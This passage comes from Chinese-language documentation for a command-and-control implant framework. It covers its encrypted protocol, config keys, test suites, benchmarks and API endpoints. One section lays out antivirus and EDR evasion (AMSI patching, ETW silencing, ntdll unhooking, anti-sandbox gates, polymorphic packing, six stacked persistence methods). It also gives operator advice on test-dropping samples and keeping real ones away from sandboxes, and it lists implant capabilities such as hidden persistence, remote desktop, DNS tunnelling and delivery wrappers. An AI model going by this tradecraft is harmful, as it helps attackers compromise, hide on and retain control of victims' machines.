- 新生成载荷默认走 **v4**（suite 0x02）：P-256 ECDH（临时+静态两重）+ PSK → HKDF-SHA256
  （info=`yitian-v4-session`，72 字节）→ AES-256-GCM；HELLO/ACK 各 117 字节，前 4 字节
  `YJ\x04\x02`。旧 v2/v3 载荷继续可用（服务端双栈），psk/会话 ID/信封/分帧不变。
- 服务端首次启动生成 `server_p256.key`（32 字节标量，权限 600，位于数据目录），公钥注入
  C#（`ServerP256PubB64`）、Python（`server_p256_pub`）、Java（`SERVER_P256_PUB_HEX`）三端。
- Python 端 v4 需要 `cryptography`（懒加载；仅旧协议时仍可纯标准库运行）；C# 用 Windows
  CNG BCrypt P/Invoke（.NET Framework 4.0 可编）；Java 用 JCA（P-256 + AES/GCM/NoPadding）。
- 测试：`tests/test_protocol_v4.py` 覆盖原语 KAT、握手、通道重放/篡改、Python 载荷 v4 TCP E2E
  与 Java/C# 跨语言 ECDH/AES-GCM 对拍；`spec/protocol.json` 为常量唯一来源。

## 7.10 管理面安全边界（1.0.5）

- **CORS 默认收紧**：`cors_origins` 为空时不下发任何 `Access-Control-Allow-*`，只允许
  同源/同站调用；外部图形化分控跨域访问需在 `server.json` 配置白名单（例如
  `"cors_origins": "https://gui.example,http://127.0.0.1:8081"`）或显式 `"*"`
  （仅本地开发）。带 Origin 的响应统一 `Vary: Origin`。
- **请求体上限**：管理面 API 单次请求体默认 **32MB**（`max_body_mb`，1~256 可调），
  超限立即 `413` + `error_code: ERR_BODY_TOO_LARGE` + `trace_id`，服务端不读取请求体；
  大文件单次上传若确需更大再调该值，或在载荷侧分片。
- **质量棘轮**：`tools/quality_gate.py` 以 `tools/quality_baseline.json` 冻结存量
  超限函数（>20）与大文件（>500 行）；新代码若新增超限或让大文件继续变大，CI 失败。
  拆分大文件后可缩小基线，不允许直接刷新基线绕过。

---


# 第八部分 · 边界与注意事项

## 8.1 技术边界

| 项 | 限制 | 说明 |
|---|---|---|
| SOCKS5 | 只代理 TCP | UDP / ICMP 不走，ping 不通 |
| 跳板 | 只支持 tcp 传输会话 | HTTP/DNS 撑不起双向流 |
| beacon 存活 | sleep ≤ 150 秒 | 超 180 秒没心跳被判死 |
| `cat` | ≤ 2 MB | 大文件用 `download` |
| `grab` | 默认 50 MB 上限 | 用 `max_mb=` 调 |
| 截屏 | 需目标机有 PIL | C# 轨自带实现，无此限制 |
| `--lang cs` | Windows 需要 `csc.exe`；Linux 服务器装 Mono + 官方引用程序集也可编译 | 本地 Windows 或 5.4 的服务器路线 |
| C# 语法 | C# 5 | 无 async/await、无字符串插值 |
| DNS 传输 | 需自有域名 + NS 记录 | 公网 DNS 无法指定自定义记录 |

## 8.2 会话与数据

- 会话判死不删记录，历史可追溯
- `~/.yitian/yitian.db` 会随使用增长（任务输出是主要占用），定期清理或归档
- 回收区 `~/.yitian/loot/` 不自动清理

## 8.3 加壳与免杀的实际效果

没有任何方案能保证不被杀。

当前实现能做到的：

| 层面 | 手段 | 效果 |
|---|---|---|
| 静态 | AST 压缩 + lzma + ChaCha20 + 多态 stub | 无源码、无字符串特征、每次哈希不同 |
| 体积 | 加壳后 153 KB（裸 352 KB，压到 44%） | 壳把源码与字符串特征一起吃掉 |
| 运行时 | 去 hook / AMSI 补丁 / ETW 静音 / PEB 伪装 | 绕过用户态检测 |
| 行为 | 反沙箱门禁 + 长休眠 | 熬过自动分析 |
| 持久化 | 6 种手法叠加 | 单点被清还有备份 |

做不到的：

- 内核态 EDR 的行为监控（需要驱动对抗，本框架不做）
- 内存扫描（有反 dump，但不是全内存加密）
- 云端信誉（新样本首次出现必然无信誉记录）

投放顺序：先在测试机投一个样本，确认能上线再投正式样本。
正式样本不要拿去撞沙箱。

## 8.4 已修缺陷清单

下面每一条都对应一个可复现的故障现象。改动协议层或持久化层后先跑回归：

```powershell
python tests\test_protocol.py      # 握手、重放、分片、冒充
python tests\test_hardening.py     # 登录限速、体积上限、握手超时
python tests\test_e2e.py           # 端到端上线 + 任务往返
```

| 缺陷 | 现象 | 根因 |
|---|---|---|
| `unpersist()` 无条件清空痕迹 | 自启动项删失败也报「已清除」，机器上留下谁都清不掉的自启动 | 只按「尝试过」而不按「删成功」更新台账 |
| 驻留判据用痕迹文件存在性 | 台账被清理工具删掉 → 重复安装，堆出多个启动项；台账残留 → 永不补装，重启即失联 | 把台账当成状态，判据应落到真实持久化点 |
| session 模式断线即退出 | 一次网络抖动就永久失联 | 读线程结束后把 `running` 置了 False |
| 解帧长度字段可为负 | 畸形帧抛 `OverflowException` 穿透读循环，植入体静默消失 | 只判上界没判下界，且异常类型不在 catch 范围内 |
| 容器长度不校验剩余字节 | 声明长度 4GB 的畸形帧让 32 位目标 OOM | 先按声明值分配，后校验 |
| 嵌套解包无深度限制 | 一条嵌套帧把栈打爆，`StackOverflowException` 不可捕获 | 递归下降缺闸 |
| varint 移位越界静默回卷 | 畸形帧不报错，解析出错误数值继续执行 | C# `ulong` 移位按 `& 0x3F` 取模 |
| 双管道串行读 | `shell` 执行往 stderr 刷日志的命令时永久挂死，超时保护失效 | 先 `ReadToEnd(stdout)` 再读 stderr，管道缓冲写满互等 |
| 发送持锁做网络写 | 对端不读时整条会话僵死到写超时，表现为「每隔一阵卡半分钟」 | 网络写放进了与休眠掩码互斥的临界区 |
| HTTP 侧加密未串行 | 并发轮询下同一 nonce 加密两段明文，加密自我失效 | 靠调用方自觉加锁，HTTP 路径漏了 |
| 流转发表裸 `Dictionary` | 并发读写让桶链断裂，进程 CPU 100% 卡死 | 多线程共享且无锁 |
| 流建连失败不清理 early 缓冲 | 每次失败留一份数据，批量扫描时内存单调增长到 OOM | 只有成功路径清理 |
| 流登记早于缓冲冲刷 | 字节乱序，curl 请求头跑到应答之后，目标站点偶发 400 | 两步非原子 |
| HTTP 固定 20 秒超时 | 大文件回传必然超时，且静默返回空，表现为「下载成功但 0 字节」 | 超时不按载荷大小分档 |
| 解帧每包全量复制 | 32MB 帧按 64KB 到达要复制约 8GB，大文件时 CPU 打满 | 每次 `feed` 都整体回写缓冲区 |
| 掩码还原误伤明文密钥 | 执行 mask 后重连，新会话密钥被写成垃圾，会话永久失联且无日志 | 按整张登记表解密，而休眠期间重连路径往表里追加的是明文 |
| `UHook` 冲掉 ETW 补丁 | 第一次重连后事件上报静默恢复 | 整段 `.text` 覆盖回内存，把打在 ntdll 上的补丁一起冲掉 |
| beacon 下载丢弃响应信封 | 分片超时后仍继续读完整份文件，服务端收到空洞字节流，表现为「任务成功但文件损坏」 | 非 TCP 传输的 `Roundtrip` 返回值被直接丢弃 |
| `UHook` 按磁盘 rawSize 整段覆盖 | 磁盘与内存 ntdll 版本不一致时溢出写到相邻段，`AccessViolationException` 不可捕获，进程静默死亡 | 未校验 `VirtualSize` 与模块映像大小 |
| `upload` 非原子写入 | 写入中途失败留下 0 字节或半截文件，原文件已不可恢复 | `FileMode.Create` 先截断再写 |
| `sleep` 命令改了不生效 | 长间隔会话上下发 `sleep 5`，应答「已生效」但仍要等满原间隔，期间被判掉线 | 等待用 `Thread.Sleep`，无法被唤醒 |
| `download` 声明 size 取自打开前 | 文件在传输中被追加/截断时，长度不匹配被静默接受，落盘成残缺文件 | `FileInfo.Length` 在打开之前取值 |
| `grab` 无扫描上限 | 目录里全是 0 字节或不匹配文件时遍历整棵树，任务挂起、无进度、无超时 | 截断条件只挂在「体积超限」上 |
| zip 条目数 16 位溢出 | 超过 65534 个文件时 EOCD 计数静默截断，产出的包打不开 | 未在 `Add` 时设上限 |
| 自启动枚举单值失败拖垮整键 | 一个坏值让该键剩余全部自启动项一起丢失，排查时误判「机器干净」 | 整键共用一个 `try` |
| `_sec` 只增不删 | 反复断线重连后每次掩码要处理几十块废弃密钥，CPU 与耗时线性上升、内存只涨不降 | 登记后无注销路径 |
| 掩码期间 HTTP 轮询死等 | 执行 mask 后 beacon 会话被服务端超时回收，表现为「mask 完就掉线」 | `lock` 死等，未带超时跳过 |
| 线程隐藏只覆盖主线程 | 调试器断在任一任务线程即可接管 | 后续 `new Thread` 均未设 `ThreadHideFromDebugger` |
| `_kk` 注释承诺了未实现的机制 | 注释称「休眠期随机化密钥」，全仓库无任何赋值点，XOR 密钥明文躺在 IL 常量池 | 注释与实现脱节 |
| 读循环异常被裸 `catch` 吞掉 | 上线几秒后连接消失、进程还活着却永不重连，日志一个字都没有 | `ReadLoop` 的 `Stream.Read` / `FrameReader.Feed` / `Channel.Open` 三处全用 `catch { return; }` |
| 单帧解密失败掀掉整条连接 | 一个坏帧导致读线程退出，会话永不恢复 | `Channel.Open` 裸露在 `foreach` 里，没有单帧级 try |
| 日志写入并发丢行 | 多线程同时出事时最关键的几行被吞掉 | `File.AppendAllText` 用 `FileShare.Read`，并发写抛 `IOException` 后静默丢弃 |
| `UHook` / `PatchNt` 返回值丢弃 | 剥 hook 失败、目标区间无效、`VirtualProtect` 失败这些会立刻让进程崩掉的错误，日志里全无记录 | `try { Evasion.UHook(); } catch { }` 只看副作用不看返回值 |
| `Bg` 线程工厂空 `catch` | 后台线程（reader / 任务 / 流）异常退出无任何痕迹 | 包装器 `catch (Exception) { }` 完全静默 |
| `CS0675` 符号扩展 | SQLite varint 解析在 `(long)(c & 0x7F)` 上有符号扩展 | 缺一层 `(uint)` 零扩展 |

`_kk` 保持编译期常量是有意为之。运行时随机化一个静态字段会让掩码窗口内
任何首次 `Dec()` 解出乱码，先把自己弄坏。要抗提取得把解密结果做成编译期
查找表配合控制流平坦化，成本远高于收益。`Dec()` 已加结果缓存。

读循环静默、单帧掀连接、日志丢行、返回值丢弃、`Bg` 空 catch 这五条属于同一类：
异常路径上没有任何一个环节留痕。五处静默叠加，结果就是一切看起来正常，
比给出错误结果的逻辑错误更难查。现在每处都有明确日志，`debug=true` 构建下
可从 `%TEMP%\yj_cs.log` 读到 `read:` / `frame:` / `open:` / `env:` / `thread[...]`
前缀的失败原因。

---


# 附录 A · 配置文件全项

`~/.yitian/server.json`：

| 键 | 默认 | 说明 |
|---|---|---|
| `server_name` | `yitian` | 服务端标识 |
| `bind_host` | `0.0.0.0` | 传输监听地址 |
| `tcp_port` | `8443` | TCP 传输端口 |
| `http_port` | `8080` | HTTP 传输端口 |
| `https_port` | `0` | HTTPS 端口，0 表示关闭 |
| `dns_port` | `53` | DNS 传输端口 |
| `dns_domain` | `cdn.example.com` | DNS 隧道域名 |
| `api_host` | `127.0.0.1` | API 监听地址 |
| `api_port` | `5000` | API 端口 |
| `api_token` | 随机 | 控制台登录令牌 |
| `db_path` | `~/.yitian/yitian.db` | 数据库路径 |
| `loot_dir` | `~/.yitian/loot` | 回收区 |
| `tls_cert` / `tls_key` | 空 | HTTPS 证书 |
| `default_sleep` | `5` | 默认轮询间隔 |
| `default_jitter` | `20` | 默认抖动 |
| `max_sessions` | `512` | 最大会话数 |
| `http_uri_poll` | `/api/v1/status` | HTTP 轮询路径（伪装用） |
| `http_uri_result` | `/api/v1/metrics` | HTTP 回传路径 |
| `http_user_agent` | Chrome UA | HTTP 请求的 UA |
| `log_dir` | `<数据目录>/logs` | 结构化日志与审计日志目录（1.0.4） |
| `log_stdout` | `false` | 为 true 时同时把 JSON 日志打到 stdout（或环境变量 `YJ_LOG_STDOUT=1`） |
| `max_body_mb` | `32` | 管理面 API 单次请求体上限（MB，1~256）；超限立即 413 `ERR_BODY_TOO_LARGE` |
| `cors_origins` | 空 | CORS 白名单：逗号分隔的 `http(s)://Origin` 或 `*`（仅开发）；空 = 仅同源/同站 |

改了配置必须重启服务端，Python 代码改动也一样。


# 附录 B · 测试

测试是脚本式的：每个文件导入即执行、末尾 `sys.exit`，不依赖 pytest。
`pytest tests\` 收集不到任何用例（顶层代码在收集阶段就跑完并退出了），
只能逐个 `python` 运行。

```powershell
# 全量
Get-ChildItem tests\test_*.py | ForEach-Object {
    python $_.FullName
    echo "$($_.Name) rc=$LASTEXITCODE"
}
```

全量 48 个套件由 `tests/helpers/runall.py` 统一运行，下面列主要套件：

| 套件 | 覆盖 |
|---|---|
| `test_crypto` | RFC 7748 / 8439 / 5869 向量 |
| `test_protocol` | 握手、重放、分片、无 PSK 冒充被拒、v2/v3 双版本兼容 |
| `test_crypto_concurrent` | 16 线程 × 500 帧，nonce 唯一性 |
| `test_e2e` | TCP 端到端 |
| `test_http_socks` | HTTP beacon + SOCKS5 回显 |
| `test_dns` | DNS 隧道 shell / sysinfo |
| `test_p2p` | RELAY 路由 |
| `test_p2p_e2e` | 父子级联 shell |
| `test_api` | REST + WebSocket |
| `test_hardening` | 登录限速、常量时间比较、HTTP 体积上限、TCP 握手超时、DNS 缓冲上限 |
| `test_bruteforce_gc` | 爆破记录表过期回收 |
| `test_confine` | 命令白名单与路径约束 |
| `test_registry_cap` | 会话注册表容量上限与淘汰 |
| `test_multi_session` | 同 build 多机、同 NAT 双机、漫游换 IP、rekey、重启恢复、老库迁移、wipe 令牌按机 |
| `test_sizes` | 载荷体积与 README / PPT 上的数字一致 |
| `test_cs_build` | C# 载荷真实 csc 编译（明文 + 加壳），校验 v2 标记与 `host_uid` 已编入、加壳后不可见 |
| `test_crypto_backend` | 纯实现 vs cryptography 后端：X25519 / AEAD 逐字节一致、篡改拒绝、非法后端变量报错（缺库时明确 SKIP） |
| `test_config_validation` | 启动期配置校验：端口越界/冲突、token 过短、TLS 半配置、目录不可写均被拒；坏配置不落盘 |
| `test_hardening_102` | 安全响应头 + CSP、host_label 去重、loot 真实路径拦截、HTTP/TCP 并发上限、启动日志脱敏 |
| `test_protocol_ssot` | spec/protocol.json 与三端生成文件同步；sid/sid2/sid3/PSK/frame 黄金向量；javac 编译 ProtoGen/Proto/Crypto |
| `test_protocol_vectors` | Java（javac/java）与 C#（Windows csc.exe）真实编译运行，对拍 spec/test_vectors.json 的 sid/sid3/psk/frame/常量 |
| `test_api_boundaries` | api 包模块行数（告警 500 / 硬上限 650）、包内无循环导入、Mixin 组合与旧导入符号 |
| `test_route_matrix` | 44 条路由 × 未授权 401 + error_code/trace_id + 安全头；404/OPTIONS/登录错误码 |
| `test_semaphore_bounds` | BoundedSemaphore(2) 打满即拒、不新增线程、finally 归还、归还后可继续处理 |
| `test_logging_audit` | JSON 行日志、审计字段、trace_id 串联、token/口令/SOCKS 密码脱敏、错误码、600 权限 |
| `test_cors_body_limits` | CORS 默认同源/白名单回显/显式 `*`；请求体上限 413 + ERR_BODY_TOO_LARGE；配置校验 |
| `test_delivery_unit` | delivery 包 19 种外壳用假 exe 全部生成非空产物 |
| `test_listeners_unit` | listeners 包 read_hello v2/v3/v4 回显与坏魔数/未知版本拒绝、_b32/_unb32 往返 |
| `test_cli_commands_unit` | cli_commands 纯辅助函数、argparse --help 构建、旧导入符号保持 |
| `test_implant_units` | implant 拆分模块门面导出、identity/ops/executor 纯函数路径 |
| `test_rhythm_hotcfg` | 节律模式/空闲退避/活跃时段/门控；状态 HMAC 与 hotcfg 校验/幂等/持久化 |
| `test_architecture` | 分层依赖方向与模块级循环检测（arch_check.py）；合成环识别自检 |
| `test_quality_gate` | 质量棘轮门禁当前通过、基线存在、超复杂函数可被识别 |
| `test_protocol_v4` | 协议 v4：P-256/HKDF/AES-GCM 原语、v4 握手与通道（重放/篡改）、Python 载荷 v4 E2E、Java/C# 跨语言向量对拍 |

`test_multi_session` 值得单独说一句：它盖的是「同一份载荷投多台机器」
这条主用法。同 NAT 双机、同机换 build、重连换 IP 三种场景都会让
「上线成功但命令全超时」，而界面上看不出任何异常——机器是绿的。
这类 bug 靠手点发现不了，只能靠用例。

`test_sizes` 是把文档里的数字也纳入测试。行数、体积这类东西
改代码时不会有人记得同步，写进断言就变成失败而不是错话。

测试构建的植入体显式带 `autopersist=False, autohide=False`，
不会在开发机写隐藏副本和 HKCU Run。早期版本没带这两个参数，
测试跑完会在本机留下真实驻留（`~/.yj_persist.json` 与隐藏副本）。


# 附录 C · 环境依赖

| 包 | 用途 | 不装会怎样 |
|---|---|---|
| （无） | 服务端核心 | — |
| `pillow` | 截屏 / 图标处理 | `screenshot` 返回「不可用」 |
| `cryptography` | X25519 / ChaCha20-Poly1305 标准后端（服务端、Linux 轨） | 自动退回纯 Python 实现，仍可运行，只是慢一些 |
| `paramiko` | `deploy_srv.py` 部署 | 部署脚本用不了 |
| `pytest` | 不需要 | 测试是脚本式，直接 `python tests\test_xxx.py` |

安装（CI/本地统一，带哈希校验）：`python -m pip install --require-hashes -r requirements-dev.lock`
运行期只要可选依赖时：`python -m pip install --require-hashes -r requirements.lock`

# 附录 D · 凭据与环境变量

仓库里不存任何口令、IP、token。涉及真实环境的脚本都从环境变量读，
模板见 `.env.example`：

```powershell
Copy-Item .env.example .env      # 填好值；.env 已被 .gitignore 排除
```

| 变量 | 用途 |
|---|---|
| `YJ_HOST` / `YJ_SSH_PORT` / `YJ_SSH_USER` / `YJ_SSH_PWD` | `deploy_srv.py`、`verify_deploy.py` 的 SSH 目标 |
| `YJ_API` | 控制台基地址，如 `http://127.0.0.1:5000` |
| `YJ_API_PWD` | 控制台登录口令 |
| `YJ_API_TOKEN` | API Bearer Token（见 `~/.yitian/server.json`） |
| `YJ_PAYLOAD_HOST` | 生成载荷时默认填入的回连地址 |
| `YJ_KS_PASS` | APK 签名 keystore 口令；留空则按项目路径哈希派生 |

`tools/_env.py` 提供 `need()` / `opt()`，不给默认值兜底：漏填就 `SystemExit(2)`
并打印变量名。留默认值的后果是脚本安静地往错误的机器上推代码，比直接报错难查。


# 附录 E · 基准与长稳

工具：[tools/bench.py](../tools/bench.py)。全程只连本机回环：临时目录起 team server
（TCP + API），由 `tests/helpers/mkpayload.py` 生成真实 Python 会话载荷并启动子进程，
循环打 `GET /api/v2/state` 与 `shell echo BENCH_OK` 任务 round-trip。

## 运行

```powershell
python tools\bench.py --duration 30 --out bench_30s.json          # 冒烟
python tools\bench.py --duration 7200 --out bench_2h.json         # 2 小时
python tools\bench.py --duration 86400 --out bench_24h.json       # 24 小时
python tools\bench.py --duration 10 --tasks-per-sec 50            # 更密的任务
```

输出 JSON 字段：`ok`、`duration_s`、`api_requests/api_errors`、`api_latency_ms{p50,p95,p99}`、
`tasks_ok/tasks_err`、`task_latency_ms{...}`、`rss_mb{start,end,delta,peak}`、
`handles{start,end,delta}`、`errors[]`。任何错误都会使退出码非 0。

## 长稳判读建议

- 2h/24h 运行的 `api_errors`、`tasks_err` 必须为 0；`errors[]` 给出前 20 条原因。
- `rss_mb.delta` 与 `handles.delta` 不应持续单调上升；短时抖动看 `peak` 与基线对比。
- 记录每次运行的 JSON 到 Release 附件或 issue，作为后续版本对比基线。

## 历史基准留档（1.0.5 开发机 · Windows · Python 3.12 · 本地回环）

每次提交 CI 只跑 3 秒冒烟（`quality gates` job），2h/24h 由维护者按上表手工执行并留档。
开发机 10 秒冒烟（`--duration 10`）实测：

- API `GET /api/v2/state`：p50 ≈ 14 ms，p95 ≈ 29 ms（本地同进程回环 + urllib 每次新建连接）；
- 任务 round-trip（Python 会话，每次提交后 10ms 轮询）：p50 ≈ 78 ms，p95 ≈ 91 ms；
- 进程 RSS 约 43→46 MB（3 秒 28 个任务后 +2.8 MB），句柄 260→314（含预热/线程池首次创建，长稳应看趋势而非首秒）。

> 具体数值随机器负载波动，以上为量级参考；以 `--out` 的实际 JSON 为准。

## 1.0.8 实测 120 秒长稳基线（本地 Windows · Python 3.12 · 20 tasks/s）

结果 JSON 留档：[tests/bench/results/1.0.8_120s.json](../tests/bench/results/1.0.8_120s.json)。

- 时长 120s，API `GET /api/v2/state` 1170 次 / 0 错误；任务 round-trip 1170 次 / 0 错误；
- API 延迟 p50 13.33ms / p95 15.96ms / p99 27.01ms；
- 任务延迟 p50 76.45ms / p95 90.99ms / p99 93.35ms；
- 进程 RSS 43.99 → 47.23 MB（+3.24 MB，峰值 47.24）；句柄 269 → 322（+53，首分钟线程池/日志文件初始化后趋稳）；
- 2h/24h 真跑：由 `.github/workflows/soak.yml` 手动触发（可填 86400）或每周计划自动跑 2h，
  结果以 artifact `bench_soak.json` 留档；本地可用同一条 `--duration 7200/86400` 命令执行。

## 1.3.x 新接口与入口速查

以下接口除 `/b/<token>` 外都需要 `Authorization: Bearer <api_token>`，默认地址 `http://127.0.0.1:5000`。

| 能力 | 接口 / 入口 |
|---|---|
| 永久现构建 | 控制台构建面板固定一行命令；`POST/GET /api/bootstrap`、`DELETE /api/bootstrap/<token>`；`GET /b/<token>` 免鉴权现构建 |
| 热更新 | `POST /api/update {session,payload_name,url_base?,inband?}`、`GET /api/update/<id>`；CLI `update <session> <payload> --inband` |
| 多端点 | 构建 body `endpoints:[...]`；CLI `gen --endpoints '<json>'`；`PATCH /api/sessions/<id>/config {"patch":{"endpoints":[...]}}` |
| 节律 | 构建 body `rhythm:{...}`；CLI `gen --rhythm '<json>'`；`PATCH .../config {"patch":{"rhythm":{...}}}` |
| 热配置 | `GET/PATCH /api/sessions/<id>/config`、`POST /api/sessions/<id>/wake`；支持 sleep/jitter/rhythm/kill_date/endpoints/relay_parents |
| 终端 | `POST /api/term/open|input|resize|signal|close`、`GET /api/term/<stream>`（REST/WS 流） |
| 分块传输 | `POST /api/xfer/get|put|cancel`、`GET /api/xfer/<id>`；支持 gzip/CRC32/ack/连接级 resume |
| Mesh | 构建 `mesh:{mode,parent_candidates,discovery,max_hops,max_children}`、`relay_port`；`GET /api/topology`、`GET /api/sessions/<id>/relay_candidates`；UDP `YJR1/YJA1` |
| 画像建议 | 载荷 REGISTER 上报 env；`GET /api/sessions/<id>/profile`；CLI `profile <session>`；构建 `auto_ops_level=adaptive` |
| 实时桌面 | 控制台「桌面」标签页；`POST /api/desk/open|tune|input|close`、`GET /api/desk/<stream>`；WS `desk_frame/desk_info/desk_close` |
| 命令自省 | `GET /api/v2/commands`、`/api/v2/command_groups`（读取两轨执行器源码） |
